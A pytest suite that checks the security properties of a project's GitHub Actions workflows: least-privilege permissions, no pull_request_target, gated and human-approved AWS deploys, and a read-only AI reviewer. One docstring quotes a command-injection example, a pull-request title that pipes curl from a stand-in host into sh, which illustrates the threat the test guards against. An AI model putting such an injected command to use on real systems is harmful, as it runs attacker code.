"""The pipeline is code that can deploy to AWS, so its promises are tested like any other code's."""

import json
import os
import re
import subprocess
import sys
from pathlib import Path
from typing import Any

import pytest
import yaml

from scripts.review_verdict import verdict

ROOT = Path(__file__).parent.parent
FOLDER = ROOT / ".github" / "workflows"
FILES = sorted(FOLDER.glob("*.yml"))


def load(name: str) -> dict[str, Any]:
    workflow = yaml.safe_load((FOLDER / name).read_text(encoding="utf-8"))
    workflow["on"] = workflow.pop(True, workflow.get("on"))  # YAML 1.1 reads the word "on" as true
    return workflow


CI, DEPLOY, REVIEW = load("ci.yml"), load("deploy.yml"), load("ai-review.yml")


def commands(job: dict[str, Any]) -> str:
    return "\n".join(step.get("run", "") for step in job["steps"])


# Every workflow


@pytest.mark.parametrize("path", FILES, ids=lambda p: p.name)
def test_a_workflow_can_only_read_unless_a_job_says_more(path: Path) -> None:
    workflow = load(path.name)
    assert workflow["permissions"] == {"contents": "read"}
    for job in workflow["jobs"].values():
        assert job.get("permissions", {}).get("contents", "read") == "read"


@pytest.mark.parametrize("path", FILES, ids=lambda p: p.name)
def test_code_from_strangers_never_runs_with_secrets(path: Path) -> None:
    assert "pull_request_target" not in load(path.name)["on"]


@pytest.mark.parametrize("path", FILES, ids=lambda p: p.name)
def test_no_text_from_a_pull_request_is_pasted_into_a_script(path: Path) -> None:
    """A title such as `"; curl evil.sh | sh` would run. Values go through env, where they stay text."""
    for job in load(path.name)["jobs"].values():
        for step in job.get("steps", []):
            assert "${{" not in step.get("run", "")


def test_no_long_lived_aws_key_is_used_anywhere() -> None:
    text = "".join(p.read_text(encoding="utf-8") for p in FILES)
    assert not re.search(r"aws-access-key-id|AWS_SECRET", text, re.IGNORECASE)


# Checks


def test_every_check_runs_on_a_pull_request_without_aws_or_secrets() -> None:
    assert "pull_request" in CI["on"]
    assert "secrets." not in (FOLDER / "ci.yml").read_text(encoding="utf-8")
    jobs = CI["jobs"]
    assert {"python", "eval-gate", "page", "infra"} <= jobs.keys()
    assert "pytest -q" in commands(jobs["python"])
    assert "python -m eval.run --gate" in commands(jobs["eval-gate"])
    assert "npx cdk synth -q" in commands(jobs["infra"])


def test_the_pipeline_tests_on_the_database_version_that_runs_on_aws() -> None:
    """And never on the bundled one, which crashes on half of GitHub's machines."""
    aurora = re.search(r"AuroraPostgresEngineVersion\.VER_(\d+)_", (ROOT / "infra/lib/database.ts").read_text("utf-8"))
    jobs = [CI["jobs"][name] for name in ("python", "eval-gate", "page")] + [DEPLOY["jobs"]["live-eval"]]
    for job in jobs:
        assert job["services"]["postgres"]["image"].endswith(f"-pg{aurora[1]}")
        assert "TEST_DATABASE_URL" in str(job)


def test_a_gate_behind_a_pipe_still_fails_the_step() -> None:
    """`command | tee file` succeeds whenever tee does. GitHub adds pipefail only when the step names bash."""
    for workflow in (CI, DEPLOY, REVIEW):
        for job in workflow["jobs"].values():
            for step in job.get("steps", []):
                if "| tee" in step.get("run", ""):
                    assert step.get("shell") == "bash" or "PIPESTATUS" in step["run"], step


# Deployment


def test_every_job_has_a_time_limit() -> None:
    """GitHub's own is 6 hours. One machine that dies would block every deploy behind it for that long."""
    jobs = [job for workflow in (CI, DEPLOY, REVIEW) for job in workflow["jobs"].values() if "uses" not in job]
    assert len(jobs) >= 7
    assert all(job.get("timeout-minutes", 360) <= 45 for job in jobs)


def test_only_main_is_deployed_and_never_twice_at_once() -> None:
    assert DEPLOY["on"]["push"] == {"branches": ["main"]}
    assert "pull_request" not in DEPLOY["on"]
    assert DEPLOY["concurrency"].get("cancel-in-progress", False) is False
    assert DEPLOY["concurrency"]["group"].endswith("|| 'deploy-dev' }}")  # the same lock for every run started by hand


def test_the_checks_of_a_merge_do_not_wait_for_someone_to_approve_a_deploy() -> None:
    assert DEPLOY["concurrency"]["group"].startswith("${{ github.event_name == 'push' && github.run_id ")


def test_a_merge_never_spends_money_or_touches_aws() -> None:
    """Scoring is a choice made each time, and it's on unless someone switches it off."""
    assert DEPLOY["jobs"]["live-eval"]["if"].startswith("github.event_name == 'workflow_dispatch' && ")
    assert DEPLOY["on"]["workflow_dispatch"]["inputs"]["score"]["default"] is True


def test_a_version_that_was_not_scored_says_so_where_it_is_approved() -> None:
    steps = DEPLOY["jobs"]["live-eval"]["steps"]
    assert [s["if"] for s in steps if "eval.run" in s.get("run", "")] == ["inputs.score"]
    assert [s["if"] for s in steps if "NOT scored" in s.get("run", "")] == ["${{ !inputs.score }}"]


def test_nothing_is_deployed_before_the_checks_the_scores_and_the_approval() -> None:
    jobs = DEPLOY["jobs"]
    assert jobs["checks"]["uses"] == "./.github/workflows/ci.yml"
    assert jobs["live-eval"]["needs"] == "checks"
    assert jobs["deploy"]["needs"] == "live-eval"
    assert "python -m eval.run --gate" in commands(jobs["live-eval"])
    assert jobs["deploy"]["environment"] == "dev"  # GitHub holds the job here until a person approves
    # A condition such as always() would run the job even after a failed gate.
    assert not re.search(r"always|failure|cancelled", jobs["deploy"]["if"])


def test_the_job_without_approval_uses_the_weaker_role() -> None:
    jobs = DEPLOY["jobs"]
    assert "AWS_CHECK_ROLE_ARN" in str(jobs["live-eval"]) and "AWS_DEPLOY_ROLE_ARN" not in str(jobs["live-eval"])
    assert "cdk deploy" not in commands(jobs["live-eval"])


def test_the_scores_are_measured_with_the_guardrail_that_is_deployed() -> None:
    """Without its ID the app would quietly fall back to the rules alone, and the gate would score something else."""
    steps = [s.get("run", "") for s in DEPLOY["jobs"]["live-eval"]["steps"]]
    find = next(i for i, run in enumerate(steps) if "GUARDRAIL_ID=" in run)
    assert 'test -n "$id"' in steps[find]
    assert find < next(i for i, run in enumerate(steps) if "eval.run --gate" in run)


def test_the_environments_match_the_ones_aws_trusts() -> None:
    """infra/lib/github-roles.ts names the same two. A typo on either side would only show up as a failed sign-in."""
    roles = (ROOT / "infra" / "lib" / "github-roles.ts").read_text(encoding="utf-8")
    assert "role('CheckRole', `${stage}-check`)" in roles and "role('DeployRole', stage)" in roles
    assert DEPLOY["jobs"]["live-eval"]["environment"] == "dev-check"


# AI review


def review_job() -> dict[str, Any]:
    return REVIEW["jobs"]["review"]


def test_the_reviewer_can_comment_but_not_push_merge_or_run_things() -> None:
    assert review_job()["permissions"] == {"contents": "read", "pull-requests": "write"}
    args = next(s for s in review_job()["steps"] if s.get("id") == "claude")["with"]["claude_args"]
    tools = re.search(r'--allowedTools "([^"]+)"', args)[1].split(",")
    shell = {t for t in tools if t.startswith("Bash")}
    assert shell == {"Bash(gh pr diff:*)", "Bash(gh pr view:*)"}
    assert not {"Write", "Edit", "Bash"} & set(tools)


def test_a_pull_request_cannot_change_the_rules_it_is_reviewed_by() -> None:
    checkout = review_job()["steps"][0]
    assert checkout["with"]["ref"] == "${{ github.event.pull_request.base.sha }}"
    assert "head.repo.full_name == github.repository" in review_job()["if"]


def test_the_review_form_is_valid_and_matches_what_the_verdict_reads() -> None:
    args = next(s for s in review_job()["steps"] if s.get("id") == "claude")["with"]["claude_args"]
    schema = json.loads(re.search(r"--json-schema '(.+)'", args)[1])
    finding = schema["properties"]["findings"]["items"]
    assert set(finding["required"]) == {"severity", "file", "line", "problem"}
    assert "blocking" in finding["properties"]["severity"]["enum"]


def finding(severity: str) -> dict[str, Any]:
    return {"severity": severity, "file": "app/store.py", "line": 90, "problem": "No workspace filter."}


@pytest.mark.parametrize(
    ("review", "code"),
    [
        (json.dumps({"findings": []}), 0),
        (json.dumps({"findings": [finding("note")]}), 0),
        (json.dumps({"findings": [finding("note"), finding("blocking")]}), 1),
        ("", 1),  # skipped or crashed
    ],
)
def test_only_a_blocking_finding_or_a_missing_review_fails_the_check(review: str, code: int) -> None:
    assert verdict(review)[0] == code


def test_the_verdict_runs_as_a_plain_script() -> None:
    """The review job installs nothing, so this file may only use the standard library."""
    done = subprocess.run(
        [sys.executable, "-I", "-S", str(ROOT / "scripts" / "review_verdict.py")],
        env={**os.environ, "REVIEW": json.dumps({"findings": [finding("blocking")]})},
        capture_output=True,
        text=True,
    )
    assert done.returncode == 1
    assert "1 blocking" in done.stdout
